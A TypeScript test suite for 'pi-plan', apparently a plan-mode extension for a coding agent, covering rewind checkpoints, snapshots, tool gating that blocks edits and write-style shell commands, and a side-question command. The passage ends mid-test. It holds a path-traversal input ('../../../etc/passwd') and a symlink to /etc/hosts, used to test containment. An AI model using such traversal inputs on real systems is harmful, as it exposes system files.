/**
 * Tests for pi-plan extension: prompt composition, tool gating, plan lifecycle,
 * path containment.
 */

import assert from "node:assert/strict";
import http from "node:http";
import { after, afterEach, before, describe, it } from "mocha";
import os from "node:os";
import path from "node:path";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { execFileSync } from "node:child_process";
import { initTheme } from "@earendil-works/pi-coding-agent";
import piPlanExtension, { isInsidePlansDir, snapshotUntrackedFiles } from "./index";
import { BLOCKED_TOOLS, READ_ONLY_TOOLS } from "./lib/plan-tools";
import { PLAN_MODE_SERENA_GUIDANCE } from "./lib/guidance";
import { captureRewindCheckpoint, restoreRewindCheckpoint, rewindToFlowBaseline, validateRewindCheckpoint, type RewindCheckpoint } from "./lib/lifecycle";
import { advanceGoal, registerGoal, DEFAULT_GOAL_MAX_TURNS, type GoalAccessors, type GoalState } from "./commands/goal";
import { buildFinalPrompt } from "./commands/handoff";
import { formatSpecsProgress, invalidExistingTargets, specExecutionPrompt, specSlug } from "./commands/specs";
import { workspaceContext } from "./lib/workspace-context";
import { parseModel, loadUtilityConfig } from "./lib/utility-config";

/** Real temp directory for tests that write files. */
const TMP = path.join(os.tmpdir(), "pi-plan-test-" + process.pid);
const REAL_HOMEDIR = os.homedir;
const REAL_AGENT_DIR_ENV = process.env.PI_CODING_AGENT_DIR;
before(() => {
  // getAgentDir() snapshots homedir at SDK load — the env override is the
  // reliable way to point pi-plan's settings.json at the temp home.
  process.env.PI_CODING_AGENT_DIR = path.join(TMP, ".pi", "agent");
  os.homedir = () => TMP; // still isolate other homedir-based code paths
  mkdirSync(TMP, { recursive: true });
});
after(() => {
  os.homedir = REAL_HOMEDIR;
  if (REAL_AGENT_DIR_ENV === undefined) delete process.env.PI_CODING_AGENT_DIR;
  else process.env.PI_CODING_AGENT_DIR = REAL_AGENT_DIR_ENV;
});
afterEach(cleanPrefs); // keep the isolated settings file hermetic between tests

function prefsPath(): string {
  return path.join(TMP, ".pi", "agent", "settings.json");
}
function legacyPrefsPath(): string {
  return path.join(TMP, ".pi", "agent", "pi-plan", "preferences.json");
}
function cleanPrefs(): void {
  mkdirSync(path.dirname(prefsPath()), { recursive: true });
  writeFileSync(prefsPath(), "{}\n");
  // recursive+force: covers the file form the corrupt-backup test leaves and
  // the dir form the tmp-rename test creates if a crash skips its finally.
  rmSync(`${prefsPath()}.corrupt`, { recursive: true, force: true });
  try { rmSync(legacyPrefsPath()); } catch { /* absent */ }
  try { rmSync(`${legacyPrefsPath()}.migrated`); } catch { /* absent */ }
}
/** Write pi-plan prefs into settings.json under the "pi-plan" key. */
function writePrefs(json: string): void {
  mkdirSync(path.dirname(prefsPath()), { recursive: true });
  writeFileSync(prefsPath(), JSON.stringify({ "pi-plan": JSON.parse(json) }, null, 2) + "\n");
}

function createGitRepo(prefix: string): string {
  const cwd = mkdtempSync(path.join(os.tmpdir(), prefix));
  execFileSync("git", ["init", "--quiet"], { cwd });
  execFileSync("git", ["config", "user.email", "test@test"], { cwd });
  execFileSync("git", ["config", "user.name", "Test"], { cwd });
  // The dev machine's global config signs commits via an agent that is not
  // always reachable in tests — sign nothing here.
  execFileSync("git", ["config", "commit.gpgsign", "false"], { cwd });
  writeFileSync(path.join(cwd, "README.md"), "# test");
  execFileSync("git", ["add", "-A"], { cwd });
  execFileSync("git", ["commit", "-m", "initial"], { cwd });
  return cwd;
}

describe("workflow snapshots", () => {
  it("snapshots untracked paths losslessly and detects content changes", async () => {
    const cwd = mkdtempSync(path.join(os.tmpdir(), "pi-plan-hash-"));
    execFileSync("git", ["init", "--quiet"], { cwd });
    const names = ["café.txt", "line\nbreak.txt"];
    for (const name of names) writeFileSync(path.join(cwd, name), name);

    type Entry = { path: string; hash: string; content: string };
    const first = new Map<string, Entry>((JSON.parse(await snapshotUntrackedFiles(cwd)) as Entry[]).map((entry) => [entry.path, entry]));
    assert.deepEqual([...first.keys()].sort(), [...names].sort());
    assert.equal(Buffer.from(first.get(names[0])!.content, "base64").toString(), names[0]);
    writeFileSync(path.join(cwd, names[0]), "changed");
    const second = new Map<string, Entry>((JSON.parse(await snapshotUntrackedFiles(cwd)) as Entry[]).map((entry) => [entry.path, entry]));
    assert.notEqual(second.get(names[0])?.hash, first.get(names[0])?.hash);
    chmodSync(path.join(cwd, names[1]), 0o755);
    const third = new Map<string, Entry>((JSON.parse(await snapshotUntrackedFiles(cwd)) as Entry[]).map((entry) => [entry.path, entry]));
    assert.equal(third.get(names[1])?.hash, second.get(names[1])?.hash);
    assert.equal((third.get(names[1]) as Entry & { mode: number }).mode, 0o755);
    writeFileSync(path.join(cwd, "large.txt"), "x".repeat(14 * 1024));
    assert.ok(JSON.parse(await snapshotUntrackedFiles(cwd)).some((entry: Entry) => entry.path === "large.txt"));
    writeFileSync(path.join(cwd, "large.txt"), "x".repeat(1024 * 1024 + 1));
    await assert.rejects(snapshotUntrackedFiles(cwd), /untracked content exceeds 1024 KB; commit, stage, or ignore/);
    const symlinkRepo = createGitRepo("pi-plan-symlink-");
    symlinkSync("/etc/hosts", path.join(symlinkRepo, "outside"));
    await assert.rejects(snapshotUntrackedFiles(symlinkRepo), /not a regular file: outside/);
  });
});

describe("state lifecycle", () => {
  it("captures and restores a prompt checkpoint", async () => {
    const cwd = createGitRepo("pi-plan-checkpoint-");
    writeFileSync(path.join(cwd, "README.md"), "checkpoint\n");
    writeFileSync(path.join(cwd, "keep.ts"), "export const keep = true;\n");
    const checkpoint = await captureRewindCheckpoint(cwd, "prompt-1", "Try this implementation", "test-session", "2026-01-01T00:00:00.000Z");
    writeFileSync(path.join(cwd, "README.md"), "broken\n");
    writeFileSync(path.join(cwd, "bad.ts"), "broken\n");

    const result = await restoreRewindCheckpoint(cwd, checkpoint);
    assert.notEqual(result.stash, "none");
    assert.equal(readFileSync(path.join(cwd, "README.md"), "utf8"), "checkpoint\n");
    assert.equal(readFileSync(path.join(cwd, "keep.ts"), "utf8"), "export const keep = true;\n");
    assert.equal(existsSync(path.join(cwd, "bad.ts")), false);

    execFileSync("git", ["add", "README.md"], { cwd });
    execFileSync("git", ["commit", "-m", "diverged"], { cwd });
    await assert.rejects(restoreRewindCheckpoint(cwd, checkpoint), /HEAD to match the checkpoint baseline/);
  });

  it("keeps empty directories for legacy and current snapshots", async () => {
    const cwd = createGitRepo("pi-plan-legacy-snapshot-");
    mkdirSync(path.join(cwd, "legacy"));
    const baseline = execFileSync("git", ["rev-parse", "HEAD"], { cwd, encoding: "utf8" }).trim();
    await rewindToFlowBaseline(cwd, { baseline, phase: "implement", reviewPass: 0, initialUntrackedSnapshot: "[]" });
    assert.equal(existsSync(path.join(cwd, "legacy")), true);
    const checkpoint = await captureRewindCheckpoint(cwd, "prompt-1", "Prompt", "test-session");
    mkdirSync(path.join(cwd, "new-empty"));
    await restoreRewindCheckpoint(cwd, checkpoint);
    assert.equal(existsSync(path.join(cwd, "new-empty")), true);
  });

  it("restores the whole repository when started from a subdirectory", async () => {
    const cwd = createGitRepo("pi-plan-subdir-");
    const subdir = path.join(cwd, "sub");
    mkdirSync(subdir);
    writeFileSync(path.join(cwd, "sibling.ts"), "checkpoint\n");
    writeFileSync(path.join(subdir, "child.ts"), "checkpoint\n");
    const checkpoint = await captureRewindCheckpoint(subdir, "prompt-1", "Prompt", "test-session");
    writeFileSync(path.join(cwd, "sibling.ts"), "broken\n");
    writeFileSync(path.join(subdir, "child.ts"), "broken\n");
    await restoreRewindCheckpoint(subdir, checkpoint);
    assert.equal(readFileSync(path.join(cwd, "sibling.ts"), "utf8"), "checkpoint\n");
    assert.equal(readFileSync(path.join(subdir, "child.ts"), "utf8"), "checkpoint\n");
  });

  it("restores the workflow baseline and file modes", async () => {
    const cwd = createGitRepo("pi-plan-lifecycle-");
    const plan = path.join(cwd, ".agents", "plans", "plan.md");
    mkdirSync(path.dirname(plan), { recursive: true });
    mkdirSync(path.join(cwd, "scratch"));
    writeFileSync(plan, "# Plan\n\n- [x] inspect\n- [ ] implement\n");
    chmodSync(plan, 0o755);
    writeFileSync(path.join(cwd, "README.md"), "staged\n");
    execFileSync("git", ["add", "README.md"], { cwd });
    writeFileSync(path.join(cwd, "README.md"), "unstaged\n");
    const initialUntrackedSnapshot = await snapshotUntrackedFiles(cwd);
    const baseline = execFileSync("git", ["rev-parse", "HEAD"], { cwd, encoding: "utf8" }).trim();
    const initialCachedPatch = execFileSync("git", ["diff", "--cached", "--binary", "HEAD"], { cwd, encoding: "utf8" });
    const initialUnstagedPatch = execFileSync("git", ["diff", "--binary"], { cwd, encoding: "utf8" });
    writeFileSync(path.join(cwd, "README.md"), "broken");
    writeFileSync(path.join(cwd, "bad.ts"), "broken");

    await rewindToFlowBaseline(cwd, { baseline, phase: "implement", reviewPass: 0, initialCachedPatch, initialUnstagedPatch, initialUntrackedSnapshot });
    assert.equal(readFileSync(path.join(cwd, "README.md"), "utf8"), "unstaged\n");
    assert.equal(execFileSync("git", ["show", ":README.md"], { cwd, encoding: "utf8" }), "staged\n");
    assert.equal(readFileSync(plan, "utf8"), "# Plan\n\n- [x] inspect\n- [ ] implement\n");
    assert.equal(statSync(plan).mode & 0o777, 0o755);
    assert.equal(existsSync(path.join(cwd, "bad.ts")), false);
    assert.equal(existsSync(path.join(cwd, "scratch")), true);
  });

  it("captures large patches that exceed the old 50 KB inline limit", async () => {
    const cwd = createGitRepo("pi-plan-large-patch-");
    writeFileSync(path.join(cwd, "big.ts"), "x".repeat(80 * 1024) + "\n");
    // Previously threw "workspace patch exceeds 50 KB" — now writes to an external file instead.
    const checkpoint = await captureRewindCheckpoint(cwd, "prompt-big", "Big change", "test-session");
    assert.ok(checkpoint.patchFile, "checkpoint should reference an external payload file");
    assert.ok(existsSync(checkpoint.patchFile!), "external payload file should exist on disk");
    // The session entry must NOT contain inline patches.
    assert.equal(checkpoint.cachedPatch, undefined);
    assert.equal(checkpoint.unstagedPatch, undefined);
    // Restore round-trips correctly.
    writeFileSync(path.join(cwd, "big.ts"), "broken\n");
    const result = await restoreRewindCheckpoint(cwd, checkpoint);
    assert.notEqual(result.stash, "none");
    assert.equal(readFileSync(path.join(cwd, "big.ts"), "utf8"), "x".repeat(80 * 1024) + "\n");
  });

  it("restores a legacy inline-format checkpoint without a patchFile", async () => {
    const cwd = createGitRepo("pi-plan-legacy-");
    writeFileSync(path.join(cwd, "README.md"), "legacy-checkpoint\n");
    // Simulate a checkpoint saved before external storage (inline payloads, no patchFile).
    const baseline = execFileSync("git", ["rev-parse", "HEAD"], { cwd, encoding: "utf8" }).trim();
    const legacy: RewindCheckpoint = {
      promptEntryId: "prompt-legacy",
      prompt: "Legacy",
      timestamp: "2026-01-01T00:00:00.000Z",
      baseline,
      cachedPatch: "",
      unstagedPatch: execFileSync("git", ["diff", "--binary"], { cwd, encoding: "utf8" }),
      untrackedSnapshot: "[]",
      untrackedSnapshotVersion: 1,
    };
    writeFileSync(path.join(cwd, "README.md"), "broken\n");
    await restoreRewindCheckpoint(cwd, legacy);
    assert.equal(readFileSync(path.join(cwd, "README.md"), "utf8"), "legacy-checkpoint\n");
  });

  it("validateRewindCheckpoint rejects a missing external payload before conversation rewind", async () => {
    const cwd = createGitRepo("pi-plan-missing-payload-");
    const checkpoint = await captureRewindCheckpoint(cwd, "prompt-missing", "Missing payload", "test-session");
    // Simulate the payload file being deleted (manual cleanup, disk failure, etc.).
    const { rmSync } = await import("node:fs");
    rmSync(checkpoint.patchFile!, { force: true });
    // validateRewindCheckpoint must reject so the combined-restore path fails BEFORE
    // navigating the conversation, not after.
    await assert.rejects(validateRewindCheckpoint(cwd, checkpoint), /payload not found/);
  });
});

// ── Fake Pi harness ──────────────────────────────────────────────

type EventHandler = (event: any, ctx: any) => any;

interface FakePi {
  handlers: Record<string, EventHandler[]>;
  toolDefs: Record<string, any>;
  commands: Record<string, any>;
  flags: Record<string, any>;
  shortcuts: Record<string, any>;
  activeTools: string[];
  thinkingLevel: string | null;
  modelSets: any[];
  setModelReject?: boolean;
  setModelFalse?: boolean; // setModel returns false (no auth) instead of rejecting
  entries: any[];
  sentMessages: any[];
  customMessages: any[];
  entryRenderers: Record<string, any>;
  flagValues: Record<string, any>;
  eventEmits?: any[];
  onEmit?: (event: string, data: any) => void;
  eventHandlers?: Record<string, Array<(data: any) => void>>;
}

function createFakePi(
  initialTools: string[] = [],
  flagValues: Record<string, any> = {},
): { pi: any } & FakePi {
  const state: FakePi = {
    handlers: {},
    toolDefs: {},
    commands: {},
    flags: {},
    shortcuts: {},
    activeTools: [...initialTools],
    thinkingLevel: null,
    modelSets: [],
    entries: [],
    sentMessages: [],
    customMessages: [],
    entryRenderers: {},
    flagValues: { ...flagValues },
  };

  const pi = {
    on(event: string, handler: EventHandler) {
      (state.handlers[event] ??= []).push(handler);
    },
    registerTool(def: any) {
      state.toolDefs[def.name] = def;
    },
    registerCommand(name: string, def: any) {
      state.commands[name] = def;
    },
    registerFlag(name: string, def: any) {
      state.flags[name] = def;
    },
    registerShortcut(keys: string, def: any) {
      state.shortcuts[keys] = def;
    },
    registerEntryRenderer(type: string, renderer: any) {
      state.entryRenderers[type] = renderer;
    },
    getActiveTools() {
      return [...state.activeTools];
    },
    setActiveTools(tools: string[]) {
      state.activeTools.splice(0, state.activeTools.length, ...tools);
    },
    setThinkingLevel(level: string) {
      state.thinkingLevel = level;
    },
    getThinkingLevel() {
      return state.thinkingLevel ?? "medium";
    },
    setModel(model: any) {
      state.modelSets.push(model);
      // Real Pi setModel returns Promise<boolean> — false on missing auth,
      // true on success. Rejects only on unexpected failures.
      if (state.setModelReject) return Promise.reject(new Error("No API key for model"));
      return Promise.resolve(!state.setModelFalse);
    },
    appendEntry(customType: string, data?: any) {
      state.entries.push({ customType, data });
    },
    getFlag(name: string) {
      return state.flagValues[name] ?? false;
    },
    sendUserMessage(content: string, options?: any) {
      state.sentMessages.push({ content, options });
    },
    getSessionName() { return undefined; },
    sendMessage(message: any, options?: any) {
      state.customMessages.push({ message, options });
    },
    events: {
      emit(event: string, data: any) {
        state.eventEmits ??= [];
        state.eventEmits.push({ event, data });
        state.onEmit?.(event, data);
      },
      on(channel: string, handler: (data: any) => void) {
        state.eventHandlers ??= {};
        (state.eventHandlers[channel] ??= []).push(handler);
        return () => {}; // ponytail: no-op unsubscribe
      },
    },
    exec: async (_cmd: string, _args: string[], _options?: any) => ({
      code: 0,
      stdout: "abc123def",
      stderr: "",
    }),
  };

  piPlanExtension(pi as any);
  return Object.assign(state, { pi });
}

function fakeCtx(overrides: Record<string, any> = {}): any {
  const ctx: any = {
    cwd: overrides.cwd ?? TMP,
    hasUI: overrides.hasUI ?? true,
    model: overrides.model ?? { provider: "test", id: "model-1" },
    modelRegistry: { getAvailable: () => [], find: () => undefined },
    getContextUsage: () => ({ percent: 50 }),
    isIdle: () => true,
    isProjectTrusted: () => false,
    ui: {
      theme: { fg: (_style: string, text: string) => text },
      setStatus: () => {},
      setWidget: () => {},
      notify: () => {},
      select: async (_question: string, _options: string[]) => null,
      confirm: async (_title: string, _body: string) => false,
      editor: async (_title: string, _default: string) => "",
      custom: async <T,>(_factory: any) => null as T,
      getEditorComponent: () => undefined,
      setEditorComponent: () => {},
      setEditorText: (_text: string) => {},
      getEditorText: () => "",
    },
    sessionManager: {
      getBranch: () => [],
      getSessionFile: () => "/test/session.jsonl",
      getSessionId: () => "test-session",
    },
    waitForIdle: async () => {},
    sendUserMessage: async (_content: string, _options?: any) => {},
    ...overrides,
  };
  if (overrides.ui) Object.assign(ctx.ui, overrides.ui);
  if (overrides.sessionManager) Object.assign(ctx.sessionManager, overrides.sessionManager);
  if (overrides.modelRegistry) Object.assign(ctx.modelRegistry, overrides.modelRegistry);
  return ctx;
}

// ── Tests ────────────────────────────────────────────────────────

describe("workspace utility commands", () => {
  it("registers isolated utility commands and creates safe spec slugs", () => {
    const { commands } = createFakePi(["read"]);
    for (const command of ["btw", "specs", "specs-approve", "doctor"]) assert.ok(commands[command], `/${command} registered`);
    assert.equal(specSlug("Refactor cache!"), "refactor-cache");
    assert.equal(specSlug("../../../etc/passwd"), "etc-passwd");
    assert.deepEqual(parseModel("openai-codex/gpt-5.6-sol"), { provider: "openai-codex", id: "gpt-5.6-sol" });
    assert.deepEqual(parseModel("openrouter/anthropic/claude-3-haiku"), { provider: "openrouter", id: "anthropic/claude-3-haiku" });
    assert.equal(parseModel("invalid"), undefined);
  });

  it("formats colored timestamped specs progress", () => {
    const now = new Date("2026-07-19T00:00:00.000Z");
    assert.equal(formatSpecsProgress("scanning workspace", "cyan", now), "\x1b[36m[2026-07-19T00:00:00.000Z] scanning workspace\x1b[0m");
    assert.match(formatSpecsProgress("specification written", "green", now), /^\x1b\[32m\[/);
    assert.match(formatSpecsProgress("specification failed", "red", now), /^\x1b\[31m\[/);
  });

  it("prefills a scoped implementation prompt after approving specs in TUI", async () => {
    const { commands, handlers } = createFakePi(["read", "edit"]);
    const specPath = path.join(TMP, ".agents", "specs", "spec.md");
    let editorText = "";
    const ctx = fakeCtx({
      mode: "tui",
      ui: { theme: { fg: (_style: string, text: string) => text }, setStatus: () => {}, setWidget: () => {}, notify: () => {}, getEditorComponent: () => undefined, setEditorComponent: () => {}, setEditorText: (text: string) => { editorText = text; } },
      sessionManager: { getBranch: () => [{ type: "custom", customType: "pi-plan", data: { enabled: true, specGateActive: true, specGatePlanMode: false, specPath } }] },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await commands["specs-approve"].handler("", ctx);
    assert.equal(editorText, specExecutionPrompt(".agents/specs/spec.md"));
    const result = await handlers.tool_call?.[0]({ toolName: "edit", input: { path: "x" } }, ctx);
    assert.equal(result, undefined, "approval releases the write gate");
  });

  it("hard-blocks str_replace_editor and apply_patch end-to-end in plan mode", async () => {
    // Live-caught: str_replace_editor was missing from BLOCKED_TOOLS, so it fell
    // to the per-tool confirm tier and an approval silently mutated a file
    // during read-only planning.
    const { handlers } = createFakePi(["read", "str_replace_editor", "apply_patch"], { plan: true });
    const ctx = fakeCtx({ hasUI: true });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const tc = handlers.tool_call?.[0];
    assert.ok(tc);
    for (const tool of ["str_replace_editor", "apply_patch"]) {
      const r: any = await tc({ toolName: tool, input: { command: "str_replace", path: "x", file_text: "y" } }, ctx);
      assert.ok(r?.block, `${tool} must be hard-blocked in plan mode`);
      assert.match(r.reason ?? "", /not available in plan mode/);
    }
  });

  it("reports the implementation prompt outside TUI", async () => {
    const { commands, handlers } = createFakePi(["read"]);
    const specPath = path.join(TMP, ".agents", "specs", "spec.md");
    const notices: string[] = [];
    const ctx = fakeCtx({
      mode: "rpc",
      ui: { theme: { fg: (_style: string, text: string) => text }, setStatus: () => {}, setWidget: () => {}, notify: (message: string) => notices.push(message) },
      sessionManager: { getBranch: () => [{ type: "custom", customType: "pi-plan", data: { enabled: true, specGateActive: true, specGatePlanMode: false, specPath } }] },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await commands["specs-approve"].handler("", ctx);
    assert.ok(notices.includes(specExecutionPrompt(".agents/specs/spec.md")));
  });

  it("grounds specs targets in the supplied workspace context", () => {
    const context = { files: new Set(["known.ts", "src/existing.ts"]), directories: new Set(["", "src", "lib"]) };
    const cases: Array<[string, string[]]> = [
      ["- `known.ts`", []],
      ["- `known.ts`, `missing.ts`", ["missing.ts"]],
      ["- `src/existing.ts`", []],
      ["- `missing.ts`", ["missing.ts"]],
      ["- `/tmp/missing.ts`", ["/tmp/missing.ts"]],
      ["- `../missing.ts`", ["../missing.ts"]],
      ["- `src\\missing.ts`", ["src\\missing.ts"]],
      ["- no existing target file: `proposed.ts` (new)", []],
      ["- no existing target file: `src/proposed.ts` (new)", []],
      ["- `lib/proposed.ts` (new)", ["lib/proposed.ts"]],
      ["- no existing target file: `apps/web/page.ts` (new)", ["apps/web/page.ts"]],
    ];
    for (const [line, invalid] of cases) assert.deepEqual(invalidExistingTargets(context, line), invalid, line);
  });

  it("returns captured workspace paths with the model prompt", async () => {
    const cwd = mkdtempSync(path.join(os.tmpdir(), "pi-plan-context-"));
    mkdirSync(path.join(cwd, "src")); writeFileSync(path.join(cwd, "src", "index.ts"), "export {};");
    const context = await workspaceContext(cwd);
    assert.ok(context.prompt.includes("src/index.ts"));
    assert.ok(context.files.has("src/index.ts"));
    assert.ok(context.directories.has("src"));
  });

  it("finds the latest plan inside a monthly subfolder", async () => {
    const cwd = mkdtempSync(path.join(os.tmpdir(), "pi-plan-context-"));
    mkdirSync(path.join(cwd, ".agents", "plans", "202607"), { recursive: true });
    mkdirSync(path.join(cwd, ".agents", "plans", "202608"), { recursive: true });
    writeFileSync(path.join(cwd, ".agents", "plans", "202607", "a-old.md"), "# Old plan\nolder");
    writeFileSync(path.join(cwd, ".agents", "plans", "202608", "b-new.md"), "# New plan\nnewest");
    // Make mtime ordering deterministic: newer file gets a later mtime.
    const old = new Date("2026-07-01T00:00:00Z");
    const newer = new Date("2026-08-01T00:00:00Z");
    const { utimesSync } = await import("node:fs");
    utimesSync(path.join(cwd, ".agents", "plans", "202607", "a-old.md"), old, old);
    utimesSync(path.join(cwd, ".agents", "plans", "202608", "b-new.md"), newer, newer);
    const context = await workspaceContext(cwd);
    assert.ok(context.prompt.includes("# New plan"), `latest monthly plan found: ${context.prompt.slice(context.prompt.indexOf("PLAN"))}`);
    assert.ok(!context.prompt.includes("# Old plan"), "older monthly plan not selected");
  });

  it("skips an unreadable monthly subdir instead of aborting the scan", async () => {
    const cwd = mkdtempSync(path.join(os.tmpdir(), "pi-plan-context-"));
    mkdirSync(path.join(cwd, ".agents", "plans", "good"), { recursive: true });
    mkdirSync(path.join(cwd, ".agents", "plans", "bad"), { recursive: true });
    writeFileSync(path.join(cwd, ".agents", "plans", "good", "a.md"), "# Good plan\nreadable");
    if (process.platform !== "win32") chmodSync(path.join(cwd, ".agents", "plans", "bad"), 0o000);
    try {
      const context = await workspaceContext(cwd);
      assert.ok(context.prompt.includes("# Good plan"), "readable plan surfaced despite unreadable subdir");
    } finally {
      if (process.platform !== "win32") chmodSync(path.join(cwd, ".agents", "plans", "bad"), 0o755);
    }
  });

  it("breaks equal-mtime ties deterministically by name", async () => {
    const cwd = mkdtempSync(path.join(os.tmpdir(), "pi-plan-context-"));
    mkdirSync(path.join(cwd, ".agents", "plans", "202608"), { recursive: true });
    writeFileSync(path.join(cwd, ".agents", "plans", "202608", "a.md"), "# A plan\naaa");
    writeFileSync(path.join(cwd, ".agents", "plans", "202608", "b.md"), "# B plan\nbbb");
    const same = new Date("2026-08-01T00:00:00Z");
    const { utimesSync } = await import("node:fs");
    utimesSync(path.join(cwd, ".agents", "plans", "202608", "a.md"), same, same);
    utimesSync(path.join(cwd, ".agents", "plans", "202608", "b.md"), same, same);
    const context = await workspaceContext(cwd);
    assert.ok(context.prompt.includes("# B plan"), "equal-mtime tie breaks to lexically largest name");
  });

  it("hard-blocks all non-read tools while a restored specs gate is active", async () => {
    const { handlers } = createFakePi(["read", "edit"], {});
    const ctx = fakeCtx({ sessionManager: { getBranch: () => [{ type: "custom", customType: "pi-plan", data: { enabled: true, specGateActive: true, specGatePlanMode: false, specPath: path.join(TMP, ".agents", "specs", "spec.md") } }] } });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const result = await handlers.tool_call?.[0]({ toolName: "edit", input: { path: "x" } }, ctx);
    assert.ok(result?.block);
    assert.match(result?.reason ?? "", /specs gate/);
  });

  it("specs gate allows read-classified bash and blocks writes (write gate, not a read gate)", async () => {
    const { handlers } = createFakePi(["read", "bash"], {});
    const ctx = fakeCtx({ sessionManager: { getBranch: () => [{ type: "custom", customType: "pi-plan", data: { enabled: true, specGateActive: true, specGatePlanMode: false, specPath: path.join(TMP, ".agents", "specs", "spec.md") } }] } });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const tc = handlers.tool_call?.[0];
    assert.ok(tc);
    assert.equal(await tc({ toolName: "bash", input: { command: "git status --short" } }, ctx), undefined, "read-classified bash auto-allows under specs gate");
    const result = await tc({ toolName: "bash", input: { command: "rm x" } }, ctx);
    assert.ok(result?.block);
    assert.match(result?.reason ?? "", /specs gate/);
  });
});

describe("plan-mode guidance", () => {
  it("tells agents to use Serena before raw code reads/searches", () => {
    assert.ok(PLAN_MODE_SERENA_GUIDANCE.includes("use Serena before raw reads/searches"));
    assert.ok(PLAN_MODE_SERENA_GUIDANCE.includes("serena_get_symbols_overview"));
    assert.ok(PLAN_MODE_SERENA_GUIDANCE.includes("serena_find_symbol"));
    assert.ok(PLAN_MODE_SERENA_GUIDANCE.includes("Use read for docs/config/non-code files"));
    assert.ok(PLAN_MODE_SERENA_GUIDANCE.includes("Prefer the dedicated ls/ffgrep/fffind tools (FFF: frecency-ranked, paginated) over shell commands"));
    assert.ok(PLAN_MODE_SERENA_GUIDANCE.includes("test, build, and package scripts require confirmation"));
  });
});


describe("btw", () => {
  it("registers the command and durable entry renderer", () => {
    const { commands, entryRenderers } = createFakePi(["read"]);
    assert.ok(commands.btw, "/btw registered");
    assert.ok(entryRenderers["pi-plan-btw"], "BTW entry renderer registered");
  });

  it("reports no recall on empty query with no history", async () => {
    const { commands } = createFakePi(["read"]);
    const notifications: string[] = [];
    const ctx = fakeCtx({
      mode: "print",
      hasUI: true,
      ui: { notify: (msg: string) => { notifications.push(msg); } },
      sessionManager: { getBranch: () => [], getSessionFile: () => "/test/session.jsonl" },
    });
    await commands.btw.handler("", ctx);
    assert.match(notifications[0], /No previous BTW/);
  });

  it("injects transcript context and persists a non-LLM answer", async () => {
    const { commands, entries, customMessages } = createFakePi(["read"]);
    let capturedContext: any;
    const notifications: string[] = [];
    const response: any = {
      async *[Symbol.asyncIterator]() { yield { type: "text_delta", delta: "You discussed file.ts." }; },
      result: async () => ({ stopReason: "stop", content: [{ type: "text", text: "You discussed file.ts." }] }),
    };
    const widgetCalls: unknown[] = [];
    const message = {
      type: "message", id: "1", parentId: null, timestamp: "2026-01-01T00:00:00.000Z",
      message: { role: "user", content: [{ type: "text", text: "Let's work on file.ts" }], timestamp: 1 },
    };
    const ctx = fakeCtx({
      mode: "print",
      hasUI: false,
      modelRegistry: {
        getAvailable: () => [], find: () => ({ provider: "test", id: "m", contextWindow: 16_384 }),
        getApiKeyAndHeaders: async () => ({ ok: true, apiKey: "key", headers: {}, env: {} }),
        getRegisteredProviderConfig: () => ({ streamSimple: (_model: any, context: any) => { capturedContext = context; return response; } }),
      },
      sessionManager: { getBranch: () => [message], getEntries: () => [message], getLeafId: () => "1", getSessionFile: () => "/test/session.jsonl" },
      isProjectTrusted: () => false,
      ui: { setWidget: (...args: unknown[]) => { widgetCalls.push(args); }, notify: (msg: string) => { notifications.push(msg); } },
    });

    await commands.btw.handler("What file were we discussing?", ctx);

    assert.ok(capturedContext.systemPrompt.includes("<transcript>"), "transcript injected into system prompt");
    assert.ok(capturedContext.systemPrompt.includes("file.ts"), "transcript contains session content");
    assert.equal(capturedContext.messages[0].content[0].text, "What file were we discussing?");
    assert.equal(entries.length, 1);
    assert.equal(entries[0].customType, "pi-plan-btw");
    assert.equal(entries[0].data.query, "What file were we discussing?");
    assert.equal(entries[0].data.answer, "You discussed file.ts.");
    assert.equal(typeof entries[0].data.timestamp, "number");
    assert.equal(customMessages.length, 0, "BTW answer does not enter LLM context");
    assert.equal(widgetCalls.length, 0, "BTW no longer renders a transient widget");
  });

  it("notifies the answer in non-TUI modes so RPC clients can show it", async () => {
    const { commands, entries } = createFakePi(["read"]);
    const notifications: Array<{ message: string; type?: string }> = [];
    const response: any = {
      async *[Symbol.asyncIterator]() { yield { type: "text_delta", delta: "It was file.ts." }; },
      result: async () => ({ stopReason: "stop", content: [{ type: "text", text: "It was file.ts." }] }),
    };
    const ctx = fakeCtx({
      mode: "rpc",
      hasUI: true,
      modelRegistry: {
        getAvailable: () => [], find: () => ({ provider: "test", id: "m", contextWindow: 16_384 }),
        getApiKeyAndHeaders: async () => ({ ok: true, apiKey: "key", headers: {}, env: {} }),
        getRegisteredProviderConfig: () => ({ streamSimple: () => response }),
      },
      sessionManager: { getBranch: () => [], getEntries: () => [], getLeafId: () => "1", getSessionFile: () => "/test/session.jsonl" },
      isProjectTrusted: () => false,
      ui: { notify: (message: string, type?: string) => { notifications.push({ message, type }); } },
    });

    await commands.btw.handler("What file?", ctx);

    assert.equal(entries.length, 1, "answer still persisted");
    assert.deepEqual(notifications, [{ message: "It was file.ts.", type: "warning" }]);
  });

  it("does not persist a cancelled TUI request", async () => {
    const { commands, entries } = createFakePi(["read"]);
    const notifications: string[] = [];
    const ctx = fakeCtx({
      mode: "tui",
      isProjectTrusted: () => false,
      sessionManager: { getBranch: () => [], getEntries: () => [], getLeafId: () => "1", getSessionFile: () => "/test/session.jsonl" },
      ui: {
        custom: async () => ({ cancelled: true }),
        notify: (message: string) => { notifications.push(message); },
      },
    });

    await commands.btw.handler("What changed?", ctx);
    assert.deepEqual(entries, []);
    assert.deepEqual(notifications, ["BTW cancelled."]);
  });

  it("renders only the card on the TUI success path — no notify", async () => {
    const { commands, entries } = createFakePi(["read"]);
    const notifications: string[] = [];
    const ctx = fakeCtx({
      mode: "tui",
      sessionManager: { getBranch: () => [], getEntries: () => [], getLeafId: () => "1", getSessionFile: () => "/test/session.jsonl" },
      ui: {
        custom: async () => ({ answer: "file.ts" }),
        notify: (message: string) => { notifications.push(message); },
      },
    });

    await commands.btw.handler("What file?", ctx);
    assert.equal(entries.length, 1);
    assert.deepEqual(notifications, [], "TUI success must not notify — the card is the only surface");
  });

  it("recalls the latest answer from the current branch", async () => {
    const { commands } = createFakePi(["read"]);
    let editorTitle = "";
    let editorContent = "";
